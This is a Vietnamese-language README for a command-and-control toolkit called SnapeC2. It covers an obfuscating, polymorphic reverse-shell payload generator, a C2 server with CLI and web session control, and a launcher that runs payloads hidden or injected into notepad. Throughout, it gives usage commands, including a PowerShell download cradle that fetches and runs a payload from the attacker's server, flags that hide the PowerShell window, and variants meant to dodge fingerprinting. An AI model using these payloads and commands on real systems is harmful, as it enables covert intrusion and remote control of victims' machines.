# SnapeC2

## Cấu trúc

```
SnapeController/
├── snape_shell.py   # Payload generator — tạo reverse shell payload
├── snapec2.py       # C2 server — nhận và quản lý session
└── launcher.c       # C template — chạy payload ẩn / inject vào notepad
```

---

## snape_shell.py — Payload Generator

Tạo reverse shell payload với obfuscation, multi-layer base64 encoding và HMAC challenge-response handshake.

### Cú pháp

```
python snape_shell.py <command> [options]
```

### Commands

| Command | Mô tả |
|---|---|
| `revshell` | Tạo payload reverse shell standalone |
| `server` | Host payload trên HTTP server + in download cradle |
| `polymorph` | Tạo N biến thể payload khác nhau cùng lúc |

---

### revshell

```
python snape_shell.py revshell -i <IP> -p <PORT> [options]
```

| Option | Mặc định | Mô tả |
|---|---|---|
| `-i`, `--attacker-ip` | *(bắt buộc)* | IP máy attacker |
| `-p`, `--port` | *(bắt buộc)* | Port lắng nghe |
| `-f`, `--format` | `powershell` | Format output: `powershell` `cmd` `hta` `vbs` `mshta` |
| `-o`, `--obf-profile` | `aggressive` | Mức obfuscation: `minimal` `aggressive` `random` |
| `-l`, `--layers` | `1` | Số lớp encoding: `1` `2` `3` |
| `--key` | `snapec2_secret` | HMAC shared key (phải khớp với `--key` trên server) |
| `--enc-b64` | tắt | Giấu IP/port trong base64 bên trong payload |
| `--keep-pwd` | tắt | Hiện thư mục hiện tại trong prompt (`PS $(pwd)>`) |
| `--do-not-hide` | tắt | Bỏ các flag `-NoP -sta -NonI -W Hidden` |
| `-v`, `--verbose` | tắt | In payload trước khi encode |

**Ví dụ:**

```bash
# Payload cơ bản
python snape_shell.py revshell -i 192.168.1.10 -p 4444

# Custom key (phải khớp với C2 --key)
python snape_shell.py revshell -i 192.168.1.10 -p 4444 --key "my_secret"

# Format VBS + 3 lớp encoding
python snape_shell.py revshell -i 192.168.1.10 -p 4444 -f vbs -l 3

# Giấu IP/port trong base64
python snape_shell.py revshell -i 192.168.1.10 -p 4444 --enc-b64
```

---

### server

Host payload trên HTTP server, in sẵn download cradle để chạy trên target.

```
python snape_shell.py server -i <IP> -p <PORT> [options]
```

| Option | Mặc định | Mô tả |
|---|---|---|
| `-i`, `--attacker-ip` | *(bắt buộc)* | IP máy attacker |
| `-p`, `--port` | *(bắt buộc)* | Port reverse shell |
| `--server-port` | `8000` | Port HTTP server |
| `-o`, `--outfile` | random | Tên file payload (random nếu bỏ qua) |
| `--keep-file` | tắt | Giữ file payload sau khi serve xong |
| `-f`, `--format` | `powershell` | Format output |
| `--obf-profile` | `aggressive` | Mức obfuscation |
| `-l`, `--layers` | `1` | Số lớp encoding |
| `--key` | `snapec2_secret` | HMAC shared key |

**Ví dụ:**

```bash
python snape_shell.py server -i 192.168.1.10 -p 4444
python snape_shell.py server -i 192.168.1.10 -p 4444 --server-port 9090 -o update.ps1
```

Sau khi chạy, tool in sẵn cradle để paste lên target:

```powershell
IEX(New-Object Net.WebClient).DownloadString("http://192.168.1.10:8000/update.ps1")
```

---

### polymorph

Tạo nhiều biến thể payload khác nhau (khác fingerprint, khác tên biến) trong một lần chạy.

```
python snape_shell.py polymorph -i <IP> -p <PORT> [options]
```

| Option | Mặc định | Mô tả |
|---|---|---|
| `-i`, `--attacker-ip` | *(bắt buộc)* | IP máy attacker |
| `-p`, `--port` | *(bắt buộc)* | Port reverse shell |
| `-n`, `--count` | `3` | Số biến thể cần tạo |
| `-l`, `--layers` | `1` | Số lớp encoding |
| `--key` | `snapec2_secret` | HMAC shared key |
| `--enc-b64` | tắt | Giấu IP/port trong base64 |

**Ví dụ:**

```bash
python snape_shell.py polymorph -i 192.168.1.10 -p 4444 -n 5 -l 2
```

---

## snapec2.py — C2 Server

Nhận kết nối từ target, xác thực implant qua HMAC challenge-response, quản lý session qua CLI hoặc Web UI.

### Cú pháp

```
python snapec2.py [options]
```

| Option | Mặc định | Mô tả |
|---|---|---|
| `--host` | `0.0.0.0` | Địa chỉ bind |
| `--port` | `4444` | Port lắng nghe reverse shell |
| `--web-port` | `8080` | Port Web UI |
| `--password` | `snapec2` | Mật khẩu đăng nhập Web UI |
| `--key` | `snapec2_secret` | HMAC shared key (phải khớp với payload `--key`) |
| `--no-auth` | tắt | Tắt challenge-response (dùng với msfvenom / legacy shell) |
| `--no-cli` | tắt | Tắt CLI, chỉ dùng Web UI |
| `--no-banner` | tắt | Bỏ banner khi khởi động |

**Ví dụ:**

```bash
# Mặc định (có auth)
python snapec2.py

# Custom key — phải khớp với snape_shell.py --key
python snapec2.py --key "my_secret"

# Tắt auth — dùng với msfvenom hoặc SnapeReverseTCP
python snapec2.py --no-auth

# Đổi port và password
python snapec2.py --port 9001 --web-port 8443 --password mypassword
```

### Challenge-Response Auth

Khi `--no-auth` không được bật, mỗi implant kết nối vào phải hoàn thành handshake:

```
Server → CHALLENGE:<nonce>:<timestamp>
Client → RESPONSE:<HMAC-SHA256(key, nonce+timestamp)>
```

Implant không đúng key hoặc không có handshake bị disconnect ngay, không vào session list.

Payload tạo bởi `snape_shell.py` có sẵn handshake. Msfvenom / shell tay cần `--no-auth`.

### Web UI

Truy cập `http://<IP>:<web-port>`, đăng nhập bằng password đã cấu hình.

Tính năng:
- Xem danh sách session (alive / dead)
- Gửi lệnh PowerShell đến từng session
- Quick commands: `whoami`, `ipconfig`, `systeminfo`, `netstat`, v.v.
- Event log realtime

### CLI Commands

| Lệnh | Mô tả |
|---|---|
| `sessions` | Liệt kê tất cả session |
| `interact <id>` | Vào shell tương tác với session |
| `exec <id> <cmd>` | Chạy lệnh đơn trên session |
| `kill <id>` | Kết thúc session |
| `prune` | Xóa các session đã chết |
| `clear` | Xóa màn hình |
| `exit` | Tắt server |
